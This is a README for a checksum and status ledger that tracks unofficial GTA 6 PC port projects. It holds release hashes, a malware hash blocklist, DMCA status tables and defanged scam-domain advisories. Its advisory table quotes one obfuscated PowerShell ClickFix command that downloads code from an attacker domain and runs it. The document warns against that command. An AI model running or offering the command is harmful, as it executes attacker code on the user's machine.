# GTA 6 PC Port Checksums & Open-Data Status Ledger

> **Compliance Notice:** This repository contains **0 game files, 0 copyrighted assets, 0 binary mirrors, and 0 repacks — read-only metadata and cryptographic checksums only.** Independent public-record tracker; not affiliated with Rockstar Games or Take-Two Interactive.

Public, machine-readable open-data mirror maintained by **[GTA 6 PC Port Status](https://gta6pcportstatus.com/)** (snapshot updated **2026-12-14**):

- **`386` unique SHA-256 digests** (`375` verified official & community-pinned releases [`292` stable, `81` test, `2` community-pinned via XSEmu] + **`11` confirmed spoofed malware/impostor blocklist hashes**) + Xbox Series `1.0.2.1` BLAKE3 reference digest
- **`34` tracked projects** (`16` live `HTTP 200` ports [noting `Broadside-RT` officially unmaintained Dec 12], `9` DMCA `HTTP 451`, `4` removed `HTTP 404`, `5` multi-runner launchers, stream tools & trainers)
- **`20` crash & exit-code diagnostic signatures** (including `-529697949` / `0xE06D7363` C++ unhandled exception, Frame 0 `0x80000003` / `LARP_ALLOW_NO_RT=1` / `DelusionFix` / MiniXS RT-ON, `crashes.log` `+0x...` offsets, DXGI GPU faults & PowerShell checks)
- **RSS 2.0 feed** (`feed.xml`) combining all 19 telemetry changelog milestones and 4 investigative news dispatches (complementing the live on-site dispatch feed at [https://gta6pcportstatus.com/rss.xml](https://gta6pcportstatus.com/rss.xml))

---

## Interactive Web Tools & Live Pages

Use the zero-upload browser tools on **[gta6pcportstatus.com](https://gta6pcportstatus.com/)** for live telemetry and instant verification:

| Tool / Section | Canonical URL | What It Does |
| :--- | :--- | :--- |
| **Live Dual-Track Status Board** | [https://gta6pcportstatus.com/](https://gta6pcportstatus.com/) | Official Rockstar PC status (`NOT ANNOUNCED`) + live 34-project HTTP/DMCA tracker (`Stage 4 of 6`) |
| **Browser-Local SHA-256 Verifier & Scam Check** | [https://gta6pcportstatus.com/scam-check/](https://gta6pcportstatus.com/scam-check/) | Drag-and-drop WebCrypto SHA-256 file verifier (`0` bytes uploaded) across `386` digests + `11`-hash malware blocklist |
| **Exit-Code & `crashes.log` Decoder** | [https://gta6pcportstatus.com/crash-fixes/](https://gta6pcportstatus.com/crash-fixes/) | Filter all `20` signed exit codes (`-529697949`, `-2005270523`, `-1073741819`, `-1073740791`, `Exit 78`, `LARP_ALLOW_NO_RT=1`) & hex offsets |
| **WebGL GPU Auto-Detect & Console Parity Checker** | [https://gta6pcportstatus.com/pc-requirements/](https://gta6pcportstatus.com/pc-requirements/) | Local WebGL GPU auto-detect (`0` bytes uploaded), PS5 / Series X\|S / PS5 Pro hardware parity & runner picker |
| **13-Runner Side-by-Side Build Comparator** | [https://gta6pcportstatus.com/compare/](https://gta6pcportstatus.com/compare/) | Compare VODKA v0.7.1, Whiskey v0.1.1, Clancy v1.8.6, LarpCity v1.3.1, JAXE, MiniXS, Gimzzy V4.8, Darner DLSS 5 & more |
| **Take-Two DMCA Takedown Log** | [https://gta6pcportstatus.com/dmca-takedowns/](https://gta6pcportstatus.com/dmca-takedowns/) | Wave 1–3 GitHub filings (`~14,000+` disabled repos), Dec 11 Cloudflare notice & live survivors |

### Key & New v23 Project Dossiers
- **[Whiskey v0.1.1](https://gta6pcportstatus.com/projects/whiskey/)** *(New v23)* — NVIDIA RTX VODKA fork (`nerofrizzy/Whiskey`, BuildWatch `#2` at `94%`, `+5.1%` real gain vs `"+56% 4K"` hype, Bourbon launcher, RSA-signed `SHA256SUMS.txt`)
- **[Clancy (`clancy-larp`) v1.8.6](https://gta6pcportstatus.com/projects/clancy-larp/)** *(New v23)* — `actiVIty #1` multi-GPU Win/Linux fork (`ka1qux/clancy-larp`, XSEmu pinned) & forensic expose of attribution-stripped clone `motherforge/mothercore`
- **[JAXE v2026.12.13.1](https://gta6pcportstatus.com/projects/jaxe/)** *(New v23)* — Off-GitHub Gitea AMD fork (`git.gtahub.st/MrEikka/jaxe`, `51.5 FPS` vs `actiVIty -26` fair-test penalty, `0` official checksums / XSEmu community-pinned `v2026.12.12.2`)
- **[VIctory-RX580 v0.3.5](https://gta6pcportstatus.com/projects/victory-rx580/)** *(New v23)* — Legacy Polaris RX 580 vertex-emulated mesh fork (`bymsec/victory-rx580`, real `8–9.6 FPS` vs `35 FPS` skewed Lab average; AURA / Vodka NoMesh / LumeGX guide)
- **[Kerosene v0.11.1-alpha](https://gta6pcportstatus.com/projects/kerosene/)** *(New v23 · NOT A PORT)* — `#1` open-source MIT C++ story-mode trainer/mod menu (`ACDevkit/Kerosene`) + trainer malware alerts
- **[Veyra v2.2.5](https://gta6pcportstatus.com/projects/veyra/)** *(NOT A PORT · Critical Alert)* — Console capture + DLSS 5 frame-gen stream tool (`Likely7/Veyra-NRVideo`) + urgent `veyra-nrv[.]com` bait-and-switch trojan alert
- **[VODKA v0.7.1](https://gta6pcportstatus.com/projects/vodka/)** — `8,416★` multi-GPU fork (`skuza-oss/vodka`, first portable Linux desktop GUI, upstreamed VGLALALA Radeon fixes, `vodka-rdna v1.4.0`)
- **[LarpCity v1.3.1 & Neo neo-t12](https://gta6pcportstatus.com/larpcity/)** — `#1` starred repo (`16,775★`, `v1.3.1` Final Stable, pure-C++ `neo-t12` removing AV exclusion script, Dec 11 Cloudflare DMCA audit)
- **[Darner v2026.12.13.02](https://gta6pcportstatus.com/projects/darner/)** — Single-file NVIDIA runner (`318 MB` bundling DLSS 5 + 6 GB VRAM stream budgets)
- **[MiniXS v2.1.2 / v2.2.0-rc.8](https://gta6pcportstatus.com/projects/minixs/)** — Low-VRAM single-file runner (`86` embedded HLSL shaders, `LARP_RT_DEFER_UNMAP=never` RT-ON fix)
- **[VILauncher v2.5.0](https://gta6pcportstatus.com/projects/vilauncher/)** & **[AmericasLauncher v3.2.2](https://gta6pcportstatus.com/projects/americas-launcher/)** — Multi-runner desktop managers (*NOT ports*)
- **[Kelvaroq Forensic Audit](https://gta6pcportstatus.com/projects/kelvaroq/)** — DMCA `451`, private `kelvaroq.eu` NDA playtest (`0` public downloads) & LIVE replacement `kelvaroq-build/kelvaroq` `.7z` trojan alert
- **[Broadside-RT](https://gta6pcportstatus.com/projects/broadside-rt/)** — Officially **NO LONGER MAINTAINED** as of Dec 12, 2026 (commit `2ae8887bd6`; `HTTP 200`, frozen at `rt-test-14`)

---

## Active Phishing, Trojan Clusters, ClickFix & Provenance Warnings (Defanged)

> **SECURITY NOTICE:** All scam/malware domains below are intentionally **defanged** (`[.]`) with **zero clickable links**. Never visit these domains, never disable Windows Defender, and never paste obfuscated PowerShell commands from GitHub Issues or social replies.

| Campaign / Entity | Category | Forensic Verdict & Indicator (Defanged) | Advisory |
| :--- | :--- | :--- | :--- |
| **`veyra-nrv[.]com`** | Bait-and-Switch Trojan | Impersonates `Likely7/Veyra-NRVideo` (Issue `#264`); dropped `Veyra NRV.exe` (`Trojan:Win32/Wacatac.B!ml`) installing an infostealer, keylogger, and `XMRig` cryptominer under `C:\Windows\SystemHealth\Update\`, then flipped links temporarily to GitHub under an *"Unofficial page"* label to evade suspension. Official Veyra builds ship **only** on `github.com/Likely7/Veyra-NRVideo/releases`. | [Veyra Alert](https://gta6pcportstatus.com/projects/veyra/) |
| **4-Repo `*-build/*` `.7z` Cluster** | LIVE Trojan Drop Cluster | One operator cluster running 4 LIVE `HTTP 200` repos (`kelvaroq-build/kelvaroq`, `build-vodka/vodka`, `vodka-amd-build/vodka-amd`, `larpcity-build/larpcity`) dropping ~89.9–93.4 MB `.7z` trojans (`kelvaroq-build` is an exact `93,406,832 B` replacement for deleted `kelvaroq/kelvaroq`; `vodka-amd-build` & `larpcity-build` share identical `89,898,050 B` size). Official LarpCity, VODKA & Kelvaroq **never** ship `.7z` archives. | [Scam Check](https://gta6pcportstatus.com/scam-check/) · [Kelvaroq Alert](https://gta6pcportstatus.com/projects/kelvaroq/) |
| **`syslab[.]sbs` ClickFix & `gitapp[.]click`** | Obfuscated PowerShell / Password-Lure | Dec 13–14 AI-tailored GitHub Issue bots post PowerShell `-f` format-string obfuscation (`iex (irm ("sy{0}lab.s{1}s" -f "s","b"))`) live on `AmericasLauncher#894` & `VILauncher#511`; sibling 4-repo `216★` `gitapp[.]click` cluster pushes `Archive password: 123` trojan lures (`Villageuepincers`, `UniteArrowChaos`, `WraithRegentBeam`, `YottaFlamingo`). | [Scam Check](https://gta6pcportstatus.com/scam-check/) |
| **`monte-alt/vesper`** | Unverifiable Closed-Source Binaries | `180★` / `27,061` dls (`v1.0.0`), yet the repo is a 35 KB docs-only shell whose `LICENSE` declares *"closed-source Windows x64 binaries"* (`vesper.exe` / `VesperLauncher.exe`) with zero auditable source and GPL-3.0 provenance conflict flagged by PortWatch. **Do not recommend or run.** | [Scam Check](https://gta6pcportstatus.com/scam-check/) |
| **`motherforge/mothercore`** | Attribution-Stripped Clone | `actiVIty #2` anomaly (`16★` / `153` dls): forensic diff proves a mechanical search-and-replace clone of `ka1qux/clancy-larp` overwriting upstream `Marvisak/VIctory`, `larp` & `larp-amd` GPL `NOTICE` credits with `motherforge/mothercore`. **REJECT** and use upstream Clancy directly. | [Clancy Expose](https://gta6pcportstatus.com/projects/clancy-larp/) |

---

## Confirmed Malware & Impostor Blocklist (`11` Hashes)

> **DO NOT EXTRACT OR RUN** any archive matching a SHA-256 digest below. Even after spoofed GitHub repositories return `HTTP 404`, mirrors recirculate across Discord, YouTube, and file hosts.

| Threat Label | Spoofed Source | Fake Filename | Bytes | Confirmed Malicious SHA-256 | Forensic Alert |
| :--- | :--- | :--- | ---: | :--- | :--- |
| **FAKE KELVAROQ TROJAN** | `kelvaroq-build/kelvaroq (IMPOSTOR — LIVE HTTP 200)` | `Kelvaroq-x64.7z (93,406,832 B TROJAN)` | 93,406,832 B | `278210c50d114ddfd4094d2e5f7d0791b61b69b8aceac13b3979960272d605e4` | [Alert](https://gta6pcportstatus.com/projects/kelvaroq/) |
| **FAKE VODKA TROJAN** | `build-vodka/vodka (IMPOSTOR — LIVE HTTP 200)` | `VODKA-x64.7z (89,898,042 B TROJAN)` | 89,898,042 B | `541dc3a2dba17f50a4b979dc9da7a4407fb981c3a9561ed03bc74bb9cf9242c4` | [Alert](https://gta6pcportstatus.com/projects/vodka/) |
| **FAKE VODKA-AMD TROJAN** | `vodka-amd-build/vodka-amd (IMPOSTOR — LIVE HTTP 200)` | `VODKA-AMD-x64.7z (89,898,050 B TROJAN)` | 89,898,050 B | `23aa3e7d494fdfd1bc2a568c2860ea99a631646baa8f625851e1f7a81b9afe2d` | [Alert](https://gta6pcportstatus.com/projects/vodka/) |
| **FAKE AMERICASLAUNCHER TROJAN** | `Americas-Launcher/AmericasLauncher (IMPOSTOR — LIVE HTTP 200)` | `AmericasLauncher-v2.2.2-win-x64.7z (104,793,173 B TROJAN)` | 104,793,173 B | `99a7228317378805850a5a95219af11402c4b1cf5dcf5b81230409f506eba0be` | [Alert](https://gta6pcportstatus.com/projects/americas-launcher/) |
| **FAKE AMERICASLAUNCHER CLONE** | `americaslauncher-gta6/americas-launcher-cnf (IMPOSTOR — LIVE HTTP 200)` | `americas-launcher-v2.5.5.zip (115,141,872 B TROJAN)` | 115,141,872 B | `4286fb80e948f09331a5fd608396448539bc669385069b846d149ecb080bb31e` | [Alert](https://gta6pcportstatus.com/projects/americas-launcher/) |
| **FAKE LARPCITY TROJAN** | `larpcity-build/larpcity (IMPOSTOR — LIVE HTTP 200)` | `larpcity-x64.7z (89,898,050 B TROJAN)` | 89,898,050 B | `0241e0489596c052207840a51af5f977210f4c6f4c7f4dacc7c8c22bd4b7b043` | [Alert](https://gta6pcportstatus.com/larpcity/) |
| **FAKE INSTALLER TROJAN BOTNET** | `Uploadtreclip/gta6-gta-6-pc-updated & neutronattorneygraph/gta6-pc-gta-6-updated (MALWARE BOTNET)` | `Installer-x64-v1.3.8.zip (20,027,476 B TROJAN)` | 20,027,476 B | `6eb9162ca18b98ec5ac6b8784ea03e4378f93b7071f2a2a9313bd89b4996323a` | [Alert](https://gta6pcportstatus.com/scam-check/) |
| **FAKE TRAINER / PORT TROJAN** | `ProtectorProvide71/gta-6-pc-port (MALWARE BOTNET)` | `Installer-x64-v1.2.9.zip (3,575,049 B TROJAN)` | 3,575,049 B | `25a499e7aba65af6b2a26569af26f2bc477f4aed43e05dd84fc6501411855d09` | [Alert](https://gta6pcportstatus.com/projects/kerosene/) |
| **FAKE KELVAROQ TROJAN** | `kelvaroq/kelvaroq (SPOOFED ORG IMPOSTOR — HTTP 404 Dec 13)` | `Kelvaroq-x64.7z (93,406,832 B TROJAN)` | 93,406,832 B | `fbc0e1c103132c79a7051ac277c622f7ed55b1fad04cf021d8458b06901cfb9a` | [Alert](https://gta6pcportstatus.com/projects/kelvaroq/) |
| **FAKE LARPCITY CLONE** | `Larp-City/larp (IMPOSTOR)` | `larp-v1.3.1.zip (FAKE 80.6 MB)` | 80,650,402 B | `17cc634e8673f8ed3de9a311e39ad5641091f1cccc1fb5ee100db603c4c160d0` | [Alert](https://gta6pcportstatus.com/larpcity/) |
| **FAKE LARP-AMD CLONE** | `larpamd/larp-amd (IMPOSTOR)` | `larp-amd-4.6.1.zip (115.3 MB FAKE)` | 115,321,397 B | `cfd86a336c732c8e2b1e78be09df56ed1a7eb3cfc8dab21d2feff2ab1cde3510` | [Alert](https://gta6pcportstatus.com/projects/larp-amd/) |

---

## Offline Verification (CLI, PowerShell & Browser)

### 1. Offline Python CLI (Zero Dependencies)

```bash
# Verify a local file directly against data/sha256-ledger.json
python3 scripts/verify_hash.py /path/to/archive.zip

# Verify a raw 64-hex SHA-256 digest (returns exit 0 = official, 1 = unverified, 2 = MALWARE BLOCKLIST)
python3 scripts/verify_hash.py c3520e69999eee2b51a87ca44243b2a01d0ea21ee82785e66c06b87e0e77c066
python3 scripts/verify_hash.py 33570e6958582fc73304f470ec5e0d1b88c1d7225cb042a5ee521b286eca5e4e
python3 scripts/verify_hash.py 278210c50d114ddfd4094d2e5f7d0791b61b69b8aceac13b3979960272d605e4
```

### 2. Windows PowerShell / Linux / macOS One-Liners

```powershell
# Windows PowerShell
(Get-FileHash .\whiskey-win64.zip -Algorithm SHA256).Hash.ToLower()
```

```bash
# Linux / macOS
sha256sum whiskey-win64.zip
```

Prefer zero-install drag-and-drop verification? Drop any file into **[gta6pcportstatus.com/scam-check/](https://gta6pcportstatus.com/scam-check/)** — hashing runs 100% locally in your browser via WebCrypto (`0` bytes uploaded).

---

## Featured Latest Official Release Checksums

All **`375`** official & community-pinned digests (`292` stable + `81` test + `2` community-pinned across 47 tracked projects, forks, launchers & utilities) live in [`data/sha256-ledger.json`](data/sha256-ledger.json).

| Project | Release Tag | Filename | Bytes | Official SHA-256 |
| :--- | :--- | :--- | ---: | :--- |
| [VODKA](https://gta6pcportstatus.com/projects/vodka/) | `v0.7.1` | `vodka-win64.zip` | 18,398,054 B | `6a71a72e4ff896dda4811592e2cf4f1107b3929305f9e206e0d177a18bf158ff` |
| [VODKA](https://gta6pcportstatus.com/projects/vodka/) | `v0.7.1` | `vodka-linux-x86_64.tar.gz` | 13,201,406 B | `c26d034c2a29a81552bf81014f072dba3f54a965cb2217c9f34a3d5ddf8541d2` |
| [Whiskey](https://gta6pcportstatus.com/projects/whiskey/) | `v0.1.1` | `whiskey-win64.zip` | 18,977,937 B | `c3520e69999eee2b51a87ca44243b2a01d0ea21ee82785e66c06b87e0e77c066` |
| [Clancy](https://gta6pcportstatus.com/projects/clancy-larp/) | `v1.8.6` | `Clancy-1.8.6.zip` | 24,675,433 B | `a5bd5e7068ac16283c717169636f5b8ad24aa534cdb9fa613340b01befef626d` |
| [LarpCity](https://gta6pcportstatus.com/larpcity/) | `v1.3.1` | `larp-v1.3.1-windows-FULL.zip` | 133,940,605 B | `646510d49837cad8b7efc6adb5b48a7e1abcad36da95a07bee05cde66e6dd7a8` |
| [LarpCity Neo](https://gta6pcportstatus.com/larpcity/) | `neo-t12` | `larpcity-neo-t12-windows-nvidia-FULL.zip` | 133,510,783 B | `96ba41e9c86162bff26c4ef5cb88c051a9e389ad4d05a614efd52b839ec9e0b4` |
| [Darner](https://gta6pcportstatus.com/projects/darner/) | `v2026.12.13.02` | `darner.exe` | 318,203,392 B | `1597bf8713fccab3a31e9ed6ea27474acf4e0318e2f5c1f50d8191b222bd0692` |
| [AmericasLauncher](https://gta6pcportstatus.com/projects/americas-launcher/) | `v3.2.2` | `AmericasLauncher-v3.2.2-win-x64.zip` | 73,439,911 B | `9bc1cb24b3eb5a44a88cb3d43e7bcd9cb6fea0f1069cb8db0b9584b8620c8d5b` |
| [MiniXS](https://gta6pcportstatus.com/projects/minixs/) | `v2.1.2` | `MiniXS.exe` | 34,950,656 B | `d8bd77189c3ff87c620523120db5b9bf2748b9b304709493afd6a24d280f91e6` |
| [MiniXS](https://gta6pcportstatus.com/projects/minixs/) | `v2.2.0-rc.8` | `MiniXS.exe` | 35,654,144 B | `74178c7dd9d64fe6e7f69cb542229d8b9485252adfe8fb298976633a03ac1281` |
| [VILauncher](https://gta6pcportstatus.com/projects/vilauncher/) | `v2.5.0` | `VILauncher.exe` | 60,427,264 B | `6aee3c374510177a7379bdf16ff46ee56ce1837c2713e83eab04cc186cf8d3db` |
| [LARP-AMD](https://gta6pcportstatus.com/projects/larp-amd/) | `amd-4.7.3` | `larp-amd-4.7.3.zip` | Catalog digest | `37cf0273d5cd5eafaaea2547756636b1fe6449d5000b39c9d4401b3813176d85` |
| [VODKA-RDNA](https://gta6pcportstatus.com/projects/vodka/) | `v1.4.0` | `vodka-rdna-win64.zip` | 12,385,730 B | `7093a12c917558f1acbc2d111f66a70bc15a83e5408fab03e1ec4f4f3559c622` |
| [JAXE](https://gta6pcportstatus.com/projects/jaxe/) | `v2026.12.12.2` *(community-pinned)* | `jaxe-v2026.12.12.2.zip` | Catalog digest | `41bd0f641b2a997d000b90e40e0b9e85dd25e864bdd4019fb978e2e50fbe49e9` |
| [VIctory-RX580](https://gta6pcportstatus.com/projects/victory-rx580/) | `v0.3.5` | `OldWolf-rx580-simo.zip` | 71,947,706 B | `f8f46a24860ac2dfe895b54a5a27efc527da623787d32e9a3a5c186f8e8f872d` |
| [Kerosene](https://gta6pcportstatus.com/projects/kerosene/) | `v0.11.1-alpha` | `Kerosene-0.11.1-alpha-larp.zip` | 6,840,350 B | `8e30717aecf466633bc9ca058170e75a6cb30553d0585643ba00c863b0623d9c` |
| [Veyra](https://gta6pcportstatus.com/projects/veyra/) | `v2.2.5` | `Veyra-2.2.5-NVIDIA-win64-portable.zip` | 801,517,967 B | `33570e6958582fc73304f470ec5e0d1b88c1d7225cb042a5ee521b286eca5e4e` |
| [XSEmu](https://gta6pcportstatus.com/projects/xsemu/) | `v0.7.7` | `XSEmuLauncher-windows.zip` | 46,633,861 B | `caa3caec433d7b22b1bbaa1abda772f9fc93484f1dfffec80239e7eb717c2d91` |
| [Broadside-RT](https://gta6pcportstatus.com/projects/broadside-rt/) | `rt-test-14` *(unmaintained Dec 12)* | `Broadside-RT-test-14.zip` | 14,716,207 B | `3d5f9120950b68068f6695fa965d9ea3addc50173639605dc10a0267938afc66` |

**Xbox Series `1.0.2.1` Reference BLAKE3:** `b99f876b74d4a77f03af5f878223b27bd647b5c35a79d5decd9f716504239e93` *(used by runners to reject untested console patch `1.0.3.1` / `1.003.001`)*.

---

## 34-Project Live HTTP & DMCA Status Ledger (2026-12-14)

Full structured dataset: [`data/projects-status.json`](data/projects-status.json) · Live web directory: [https://gta6pcportstatus.com/projects/](https://gta6pcportstatus.com/projects/)

| # | Project | Tracked Repo Slug | Board Status | Stage | DMCA Filing |
| ---: | :--- | :--- | :--- | :--- | :--- |
| 1 | [CNF / LARP](https://gta6pcportstatus.com/projects/cnf-larp/) | `larpcity/larp` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 2 | [VODKA](https://gta6pcportstatus.com/projects/vodka/) | `skuza-oss/vodka` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 3 | [Whiskey](https://gta6pcportstatus.com/projects/whiskey/) | `nerofrizzy/Whiskey` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 4 | [Clancy (clancy-larp)](https://gta6pcportstatus.com/projects/clancy-larp/) | `ka1qux/clancy-larp` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 5 | [Kelvaroq](https://gta6pcportstatus.com/projects/kelvaroq/) | `stellarr-studio/kelvaroq` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-03-take-two.md` |
| 6 | [LARP-AMD](https://gta6pcportstatus.com/projects/larp-amd/) | `iceboerg00/larp-amd` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 7 | [Gimzzy (GIMZZY LARP)](https://gta6pcportstatus.com/projects/gimzzy/) | `atox07/GimmzyLARP-3.0-out-preload` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 8 | [MiniXS](https://gta6pcportstatus.com/projects/minixs/) | `Androtim/MiniXS` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 9 | [JAXE](https://gta6pcportstatus.com/projects/jaxe/) | `git.gtahub.st/MrEikka/jaxe` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 10 | [VIctory-RX580 (Old Wolf)](https://gta6pcportstatus.com/projects/victory-rx580/) | `bymsec/victory-rx580` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 11 | [VIctory-xmem](https://gta6pcportstatus.com/projects/victory-xmem/) | `lobomfz/VIctory-xmem` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 12 | [Darner](https://gta6pcportstatus.com/projects/darner/) | `tyr0nsur/Darner` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 13 | [Foxhound](https://gta6pcportstatus.com/projects/foxhound/) | `readmet3xt-lab/foxhound` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 14 | [AmericasLauncher (Manager)](https://gta6pcportstatus.com/projects/americas-launcher/) | `isaac-btw/AmericasLauncher` | **NOT A PORT** (`HTTP 200`) | Utility · Multi-Runner Manager | — |
| 15 | [VILauncher (Multi-Runner)](https://gta6pcportstatus.com/projects/vilauncher/) | `dazacode/vilauncher` | **NOT A PORT** (`HTTP 200`) | Utility · Cross-Platform Launcher | — |
| 16 | [Kerosene (Mod Menu)](https://gta6pcportstatus.com/projects/kerosene/) | `ACDevkit/Kerosene` | **NOT A PORT** (`HTTP 200`) | Utility · Story-Mode Trainer | — |
| 17 | [XSEmu](https://gta6pcportstatus.com/projects/xsemu/) | `zortos293/XSEmu` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 18 | [ReVIctory](https://gta6pcportstatus.com/projects/revictory/) | `ReTerryDavis/ReVIctory` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 19 | [Broadside-RT](https://gta6pcportstatus.com/projects/broadside-rt/) | `Kemerd/Broadside-RT` | **LIVE** (`HTTP 200` · *Unmaintained Dec 12*) | Stage 4 · In-Game 3D | — |
| 20 | [Project Whiplash](https://gta6pcportstatus.com/projects/whiplash/) | `vishhhh999/Whiplash-NVIDIA` | **LIVE** (`HTTP 200`) | Stage 4 · In-Game 3D | — |
| 21 | [VIctory](https://gta6pcportstatus.com/projects/victory/) | `Marvisak/VIctory` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-01-take-two-6.md` |
| 22 | [VIctory-NVIDIA](https://gta6pcportstatus.com/projects/victory-nvidia/) | `trustno1-coder/VIctory-NVIDIA` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-01-take-two-2.md` |
| 23 | [ScarlettPort](https://gta6pcportstatus.com/projects/scarlettport/) | `ZigZagBoi1/ScarlettPort` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-01-take-two-9.md` |
| 24 | [Veyra (LTT 60FPS Stream)](https://gta6pcportstatus.com/projects/veyra/) | `Likely7/Veyra-NRVideo` | **NOT A PORT** (`HTTP 200`) | Utility · Requires PS5/Xbox | — |
| 25 | [XCL](https://gta6pcportstatus.com/projects/xcl/) | `xcl-dev/xcl` | **DMCA** (`HTTP 451`) | Stage 1 · Groundwork | `2026-12-03-take-two-3.md` |
| 26 | [Belobug](https://gta6pcportstatus.com/projects/belobug/) | `Belobug/VIctory-Belobug-AMD` | **GONE** (`HTTP 404`) | Stage 4 · In-Game 3D | — |
| 27 | [Project Neptune](https://gta6pcportstatus.com/projects/neptune/) | `nebb31/ProjectNeptuneVI` | **GONE** (`HTTP 404`) | Stage 3 · Menus / Render | — |
| 28 | [victory-fork (hyphennn)](https://gta6pcportstatus.com/projects/victory-fork/) | `fxceless/victory-fork` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-01-take-two-8.md` |
| 29 | [AnyXboxX & KLBF Lab](https://gta6pcportstatus.com/projects/anyxboxx/) | `LooperSalty/AnyXboxX` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-01 Wave 2 Take-Two DMCA (HTTP 451)` |
| 30 | [VIctory-macOS](https://gta6pcportstatus.com/projects/#p-victory-macos) | `halfwave50/VIctory-macOS-halfwave50` | **DMCA** (`HTTP 451`) | Stage 4 · In-Game 3D | `2026-12-01 Wave 2 Take-Two DMCA (HTTP 451)` |
| 31 | [Project Leonida](https://gta6pcportstatus.com/projects/leonida/) | `ItsNotRexed/Leonida` | **DMCA** (`HTTP 404`) | Stage 2 · Boots | `2026-11-24-take-two.md` |
| 32 | [five-star-recomp](https://gta6pcportstatus.com/projects/#p-fivestar) | `ThatRecompDev/five-star-recomp` | **GONE** (`HTTP 404`) | Stage 2 · Boots | — |
| 33 | [CGBJ / cool_fox (MP Clip)](https://gta6pcportstatus.com/projects/#p-cgbj) | `codec-d/cool_fox` | **GONE** (`HTTP 404`) | Stage 3 · Menus / Render | — |
| 34 | [ViceHex (Save Editor)](https://gta6pcportstatus.com/projects/vicehex/) | `spk-c/ViceHex` | **NOT A PORT** (`HTTP 200`) | Utility · Save Converter | — |

---

## Repository Files & Raw Machine-Readable Endpoints

| File | Description | Raw Endpoint |
| :--- | :--- | :--- |
| [`data/sha256-ledger.json`](data/sha256-ledger.json) | `375` official/community-pinned + `11` malware blocklist (`386` total) SHA-256 digests + Xbox `1.0.2.1` BLAKE3 | [Raw JSON](https://raw.githubusercontent.com/czdtech/gta6-pc-port-checksums/main/data/sha256-ledger.json) |
| [`data/projects-status.json`](data/projects-status.json) | All `34` tracked projects (`16` LIVE, `9` DMCA, `4` GONE, `5` tools), HTTP/DMCA states & canonical backlinks | [Raw JSON](https://raw.githubusercontent.com/czdtech/gta6-pc-port-checksums/main/data/projects-status.json) |
| [`data/exit-codes.json`](data/exit-codes.json) | All `20` crash/exit-code diagnostics (`-529697949`, `0x80000003` Frame 0, `crashes.log` offsets & PowerShell commands) | [Raw JSON](https://raw.githubusercontent.com/czdtech/gta6-pc-port-checksums/main/data/exit-codes.json) |
| [`feed.xml`](feed.xml) | Valid RSS 2.0 feed (all 19 changelog milestones + 4 news dispatches) | [Raw RSS 2.0](https://raw.githubusercontent.com/czdtech/gta6-pc-port-checksums/main/feed.xml) |
| [`scripts/verify_hash.py`](scripts/verify_hash.py) | Zero-dependency Python 3 offline file & hash verifier CLI | [Raw Script](https://raw.githubusercontent.com/czdtech/gta6-pc-port-checksums/main/scripts/verify_hash.py) |
| [`LICENSE`](LICENSE) | MIT License (open JSON/XML metadata & verification script) | [Raw License](https://raw.githubusercontent.com/czdtech/gta6-pc-port-checksums/main/LICENSE) |

### Latest Investigative Dispatches
- **2026-12-13** — [GTA 6 PC Port FPS Benchmarks: GTX 1060 Up to RTX 5090](https://gta6pcportstatus.com/news/gta-6-pc-port-fps-benchmarks/) *(Benchmarks)*
- **2026-12-09** — [GTA 6 PC Port Repos Move Off GitHub After DMCA Sweeps](https://gta6pcportstatus.com/news/gta-6-pc-port-off-github-shift/) *(Ecosystem)*
- **2026-12-09** — [GTA 6 PC Port Malware Wave: Cloned GitHub Repos & Traps](https://gta6pcportstatus.com/news/gta-6-pc-port-github-malware-traps/) *(Security)*
- **2026-12-07** — [GTA 6 PC Port AI Race: Claude Limits & Coding Reality](https://gta6pcportstatus.com/news/gta-6-pc-port-claude-ai-coding/) *(Engineering)*

---

## Legal & Non-Affiliation Disclaimer

This repository publishes **only** public-record cryptographic SHA-256 checksums, HTTP/DMCA status telemetry, technical exit-code diagnostics, and RSS metadata mirrored from [https://gta6pcportstatus.com/](https://gta6pcportstatus.com/). It contains **0 game files, 0 copyrighted Rockstar Games or Take-Two Interactive assets, 0 compiled binaries, 0 binary mirrors, and 0 repacks or torrent links**. All trademarks belong to their respective owners. Licensed under the [MIT License](LICENSE).
